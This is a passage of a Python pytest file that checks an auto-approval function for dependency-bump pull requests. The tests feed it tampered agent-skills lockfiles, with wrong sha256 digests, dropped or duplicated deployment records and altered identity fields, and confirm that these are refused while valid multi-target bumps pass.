    elif case == "null-sibling-ref":
        head_lock = head_lock.replace(
            "  resolved_ref: resources-v0.99.0\n", "  resolved_ref: null\n"
        )
    else:
        head_lock += (
            "- repo_url: kzarzycki/agent-skills\n"
            "  name: resources\n"
            "  host: github.com\n"
            f"  resolved_commit: {OLD_COMMIT}\n"
            f"  resolved_ref: {OLD_TAG.replace('engineering-', 'resources-')}\n"
            "  virtual_path: resources\n"
            "  deployed_files:\n"
            "  - .claude/skills/agent-limits\n"
            f"  - {RES_LIMITS}\n"
        )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=base_manifest,
        head_manifest=head_manifest,
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) is None


def test_split_base_repoint_cannot_take_uncommitted_exception(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """When base tracks sibling `resources` at a different commit than `engineering`, repointing head lock to
    untracked `.agents` paths while `.claude` files remain committed in base is refused (F6)."""
    earlier_commit = "a" * 40
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
        RES_HYGIENE_SRC: ("100644", BLOB_HYGIENE),
    }
    base_placed = {RES_LIMITS: ("100644", BLOB_LIMITS)}
    head_placed = {RES_LIMITS: ("100644", BLOB_LIMITS)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
    ]
    base_lock = _lock(
        OLD_TAG,
        OLD_COMMIT,
        eng_deployed=(
            ".agents/skills/alpha",
            ".agents/skills/alpha/SKILL.md",
            ".agents/skills/alpha/helper.md",
        ),
    ) + (
        "- repo_url: kzarzycki/agent-skills\n"
        "  name: resources\n"
        "  host: github.com\n"
        f"  resolved_commit: {earlier_commit}\n"
        "  resolved_ref: resources-v0.0.9\n"
        "  virtual_path: resources\n"
        "  deployed_files:\n"
        "  - .claude/skills/agent-limits\n"
        f"  - {RES_LIMITS}\n"
    )
    head_lock = _lock(
        TAG,
        TAGGED,
        eng_deployed=(
            ".agents/skills/alpha",
            ".agents/skills/alpha/SKILL.md",
            ".agents/skills/alpha/helper.md",
        ),
        res_deployed=(".agents/skills/agent-limits", ".agents/skills/agent-limits/SKILL.md"),
    )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(
            OLD_TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
        ),
        head_manifest=_manifest(
            TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
        ),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=head_placed,
        base_placed=base_placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) is None


@pytest.mark.parametrize(
    "case",
    ["matching-wrong", "missing-map", "missing-pack-records", "switch-target"],
)
def test_apm_v4_digest_coverage_and_target_tampering_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """APM v4 lockfile refuses matching-but-wrong sha256 digests, dropped deployed_file_hashes, removed pack
    deployment records, and mismatched target/root prefixes (F13)."""
    if case == "switch-target":
        agents_skill = ".agents/skills/alpha/SKILL.md"
        agents_extra = ".agents/skills/alpha/helper.md"
        placed = {agents_skill: ("100644", BLOB_A), agents_extra: ("100644", BLOB_A_EXTRA)}
        changed = [
            {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
            {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
            {"filename": agents_skill, "status": "modified", "sha": BLOB_A},
        ]
        base_lock = _v4_lock(
            OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2"
        )
        head_lock = (
            _v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256).replace(
                ".claude/skills/alpha", ".agents/skills/alpha"
            )
            # Keep `target: claude` on `.agents/skills/alpha/...` records — mismatched target!
        )
        pr = _setup_subset_bump(
            monkeypatch,
            base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
            head_manifest=_manifest(TAG, eng_skills=["alpha"]),
            base_lock=base_lock,
            head_lock=head_lock,
            changed=changed,
            head_placed=placed,
            base_placed=placed,
            tagged=TAGGED_TWO_SKILLS,
            release_files=V4_RELEASE_FILES,
        )
        assert approvals.pin_target(pr) is None
        return

    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_lock = _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2")
    if case == "matching-wrong":
        wrong_sha = "sha256:" + "0" * 64
        head_lock = _v4_lock(TAG, TAGGED, skill_hash=wrong_sha, extra_hash=ENG_A_EXTRA_SHA256)
    elif case == "missing-map":
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            include_hash_map=False,
        )
    else:
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            include_pack_deployments=False,
        )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) is None


def test_apm_v4_multi_target_agents_and_claude_refresh_passes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A realistic APM v4 multi-target lockfile (.agents -> antigravity, .claude -> claude) with real sha256 digests
    passes (F13)."""
    agents_skill = ".agents/skills/alpha/SKILL.md"
    agents_extra = ".agents/skills/alpha/helper.md"
    placed = {
        agents_skill: ("100644", BLOB_A),
        agents_extra: ("100644", BLOB_A_EXTRA),
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": agents_skill, "status": "modified", "sha": BLOB_A},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]

    def multi_lock(ref: str, commit: str, skill_hash: str, extra_hash: str) -> str:
        return f"""\
lockfile_version: '4'
apm_version: 0.39.2
manifest_targets:
- antigravity
- claude
dependencies:
- repo_url: kzarzycki/agent-skills
  name: engineering
  host: github.com
  resolved_commit: {commit}
  resolved_ref: {ref}
  virtual_path: engineering
  is_virtual: true
  package_type: skill_bundle
  deployed_files:
  - .agents/skills/alpha
  - {agents_skill}
  - {agents_extra}
  - .claude/skills/alpha
  - {ENG_A_SKILL}
  - {ENG_A_EXTRA}
  deployed_file_hashes:
    {agents_skill}: {skill_hash}
    {agents_extra}: {extra_hash}
    {ENG_A_SKILL}: {skill_hash}
    {ENG_A_EXTRA}: {extra_hash}
deployments:
- kind: project-relative
  target: antigravity
  value: .agents/skills/alpha
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: null
- kind: project-relative
  target: antigravity
  value: {agents_skill}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {skill_hash}
- kind: project-relative
  target: antigravity
  value: {agents_extra}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {extra_hash}
- kind: project-relative
  target: claude
  value: .claude/skills/alpha
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: null
- kind: project-relative
  target: claude
  value: {ENG_A_SKILL}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {skill_hash}
- kind: project-relative
  target: claude
  value: {ENG_A_EXTRA}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {extra_hash}
"""

    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=multi_lock(OLD_TAG, OLD_COMMIT, "sha256:old1", "sha256:old2"),
        head_lock=multi_lock(TAG, TAGGED, ENG_A_SHA256, ENG_A_EXTRA_SHA256),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) == TAG


def test_existing_transitive_hook_at_earlier_base_commit_passes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An existing transitive hook package (`guards-hooks`) pinned at an earlier base commit than `engineering`
    passes when bumped alongside `engineering` to the target release (F14)."""
    earlier_commit = "a" * 40
    hook_path = ".claude/hooks/guards-hooks/hooks/hold_guard.py"
    hook_src = "guards-hooks/hooks/hold_guard.py"
    hook_blob = "6" * 40
    tagged = {**TAGGED_TWO_SKILLS, hook_src: ("100755", hook_blob)}
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        hook_path: ("100755", hook_blob),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
        {"filename": hook_path, "status": "modified", "sha": hook_blob},
    ]
    hooks_entry = (
        "- repo_url: kzarzycki/agent-skills\n"
        "  name: guards-hooks\n"
        "  host: github.com\n"
        "  resolved_commit: {commit}\n"
        "  resolved_ref: guards-hooks-{ver}\n"
        "  virtual_path: guards-hooks\n"
        "  deployed_files:\n"
        f"  - {hook_path}\n"
    )
    base_lock = _lock(OLD_TAG, OLD_COMMIT) + hooks_entry.format(commit=earlier_commit, ver="v0.0.9")
    head_lock = _lock(TAG, TAGGED) + hooks_entry.format(commit=TAGGED, ver="v0.99.0")
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) == TAG


@pytest.mark.parametrize(
    "case",
    ["changed-dep-name", "extra-deployment-key", "changed-deployment-content-hash"],
)
def test_v4_identity_and_deployment_record_regressions_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Changed non-generated identity field (`name`), extra unexpected key on a v4 deployment record, or changed
    `content_hash` on a valid deployment path are all refused (F16)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_lock = _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2")
    if case == "changed-dep-name":
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            dep_name="hijacked",
        )
    elif case == "extra-deployment-key":
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            extra_deploy_key="  extra_key: evil\n",
        )
    else:
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            deploy_skill_hash="sha256:" + "f" * 64,
        )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) is None


# --- P5 fixes: F13 (unique deployed_files + complete v4 file-record coverage),
#     F17 (duplicate deployment record, dir content_hash, altered stale record, copied root LICENSE, failed read) ---


@pytest.mark.parametrize(
    "case",
    ["v4-drop-row-and-record", "v4-drop-row-hash-and-record", "v4-duplicate-deployed-file"],
)
def test_v4_dropped_file_record_and_duplicate_deployed_file_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Deleting a file from both deployed_files and v4 deployments while its enclosing directory remains, or listing
    the same path twice in deployed_files, is refused (F13)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_lock = _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2")
    head_lock = _v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256)
    extra_deploy_block = (
        "- kind: project-relative\n"
        "  target: claude\n"
        f"  value: {ENG_A_EXTRA}\n"
        "  runtime: null\n"
        "  scope: project\n"
        "  owners:\n"
        "  - kzarzycki/agent-skills/engineering\n"
        "  active_owner: kzarzycki/agent-skills/engineering\n"
        f"  content_hash: {ENG_A_EXTRA_SHA256}\n"
    )
    if case == "v4-drop-row-and-record":
        head_lock = head_lock.replace(f"  - {ENG_A_EXTRA}\n", "", 1).replace(
            extra_deploy_block, "", 1
        )
    elif case == "v4-drop-row-hash-and-record":
        head_lock = (
            head_lock.replace(f"  - {ENG_A_EXTRA}\n", "", 1)
            .replace(f"    {ENG_A_EXTRA}: {ENG_A_EXTRA_SHA256}\n", "", 1)
            .replace(extra_deploy_block, "", 1)
        )
    else:
        head_lock = head_lock.replace(
            f"  - {ENG_A_SKILL}\n", f"  - {ENG_A_SKILL}\n  - {ENG_A_SKILL}\n", 1
        )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) is None


@pytest.mark.parametrize(
    "case",
    ["duplicate-deployment-record", "dir-with-content-hash"],
)
def test_v4_duplicate_deployment_record_and_dir_content_hash_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """A duplicate deployment record for the same owner and path, or a non-null content_hash on a directory
    deployment record, is refused (F17)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_lock = _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2")
    if case == "duplicate-deployment-record":
        dup_record = (
            "- kind: project-relative\n"
            "  target: claude\n"
            f"  value: {ENG_A_SKILL}\n"
            "  runtime: null\n"
            "  scope: project\n"
            "  owners:\n"
            "  - kzarzycki/agent-skills/engineering\n"
            "  active_owner: kzarzycki/agent-skills/engineering\n"
            f"  content_hash: {ENG_A_SHA256}\n"
        )
        head_lock = _v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            extra_deployments=dup_record,
        )
    else:
        head_lock = _v4_lock(
            TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256
        ).replace(
            "  value: .claude/skills/alpha\n"
            "  runtime: null\n"
            "  scope: project\n"
            "  owners:\n"
            "  - kzarzycki/agent-skills/engineering\n"
            "  active_owner: kzarzycki/agent-skills/engineering\n"
            "  content_hash: null\n",
            "  value: .claude/skills/alpha\n"
            "  runtime: null\n"
            "  scope: project\n"
            "  owners:\n"
            "  - kzarzycki/agent-skills/engineering\n"
            "  active_owner: kzarzycki/agent-skills/engineering\n"
            f"  content_hash: {ENG_A_SHA256}\n",
            1,
        )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) is None


def test_v4_altered_stale_deployment_record_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An unchanged stale PACK_REPO deployment record passes, while altering it in head is refused (F17)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    stale_dep = (
        "- repo_url: kzarzycki/agent-skills\n"
        "  name: resources\n"
        "  host: github.com\n"
        f"  resolved_commit: {OLD_COMMIT}\n"
        f"  resolved_ref: {OLD_TAG.replace('engineering-', 'resources-')}\n"
        "  virtual_path: resources\n"
        "  is_virtual: true\n"
        "  package_type: skill_bundle\n"
        "  deployed_files:\n"
        f"  - {RES_LIMITS}\n"
    )

    def stale_deploy(content_hash: str) -> str:
        return (
            "- kind: project-relative\n"
            "  target: claude\n"
            f"  value: {RES_LIMITS}\n"
            "  runtime: null\n"
            "  scope: project\n"
            "  owners:\n"
            "  - kzarzycki/agent-skills/resources\n"
            "  active_owner: kzarzycki/agent-skills/resources\n"
            f"  content_hash: {content_hash}\n"
        )

    def with_stale(lock: str, stale_hash: str) -> str:
        return lock.replace(
            "\ndeployments:\n",
            f"\n{stale_dep}deployments:\n",
            1,
        ).replace(
            "\nlocal_deployed_files:\n",
            f"\n{stale_deploy(stale_hash)}local_deployed_files:\n",
            1,
        )

    base_lock = with_stale(
        _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2"),
        "sha256:stale111",
    )
    head_lock_same = with_stale(
        _v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256),
        "sha256:stale111",
    )
    head_lock_altered = with_stale(
        _v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256),
        "sha256:tampered",
    )

    pr_same = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock_same,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr_same) == TAG

    pr_altered = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock_altered,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr_altered) is None


def test_v4_copied_root_license_verified_digest_passes_and_wrong_digest_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A copied root LICENSE file in a skill folder passes with its verified sha256 digest and is refused with a
    wrong digest (F17)."""
    license_path = ".claude/skills/alpha/LICENSE"
    license_blob = "7" * 40
    license_text = "MIT License\n"
    license_sha256 = f"sha256:{hashlib.sha256(license_text.encode()).hexdigest()}"
    wrong_sha256 = "sha256:" + "0" * 64
    tagged = {**TAGGED_TWO_SKILLS, "LICENSE": ("100644", license_blob)}
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        license_path: ("100644", license_blob),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]

    def lock_with_license(ref: str, commit: str, s_hash: str, e_hash: str, lic_hash: str) -> str:
        lic_deploy = (
            "- kind: project-relative\n"
            "  target: claude\n"
            f"  value: {license_path}\n"
            "  runtime: null\n"
            "  scope: project\n"
            "  owners:\n"
            "  - kzarzycki/agent-skills/engineering\n"
            "  active_owner: kzarzycki/agent-skills/engineering\n"
            f"  content_hash: {lic_hash}\n"
        )
        return (
            _v4_lock(
                ref,
                commit,
                skill_hash=s_hash,
                extra_hash=e_hash,
                extra_deployments=lic_deploy,
            )
            .replace(
                f"  - {ENG_A_EXTRA}\n",
                f"  - {ENG_A_EXTRA}\n  - {license_path}\n",
                1,
            )
            .replace(
                f"    {ENG_A_EXTRA}: {e_hash}\n",
                f"    {ENG_A_EXTRA}: {e_hash}\n    {license_path}: {lic_hash}\n",
                1,
            )
        )

    base_lock = lock_with_license(
        OLD_TAG, OLD_COMMIT, "sha256:old1", "sha256:old2", "sha256:oldlic"
    )
    release_files = {**V4_RELEASE_FILES, "LICENSE": license_text}

    pr_ok = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=lock_with_license(TAG, TAGGED, ENG_A_SHA256, ENG_A_EXTRA_SHA256, license_sha256),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
        release_files=release_files,
    )
    assert approvals.pin_target(pr_ok) == TAG

    pr_bad = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=lock_with_license(TAG, TAGGED, ENG_A_SHA256, ENG_A_EXTRA_SHA256, wrong_sha256),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
        release_files=release_files,
    )
    assert approvals.pin_target(pr_bad) is None


def test_v4_failed_release_read_during_digest_verification_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """When file_at raises while reading a release file for sha256 digest verification, pin_target refuses (F17)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_lock = _v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2")
    head_lock = _v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256)
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    orig_file_at = approvals.file_at

    def failing_file_at(at: str, path: str, repo: str | None = None) -> str | None:
        if repo == approvals.PACK_REPO and at == TAGGED:
            raise subprocess.CalledProcessError(1, ["gh", "api"])
        return orig_file_at(at, path, repo=repo)

    monkeypatch.setattr(approvals, "file_at", failing_file_at)
    assert approvals.pin_target(pr) is None
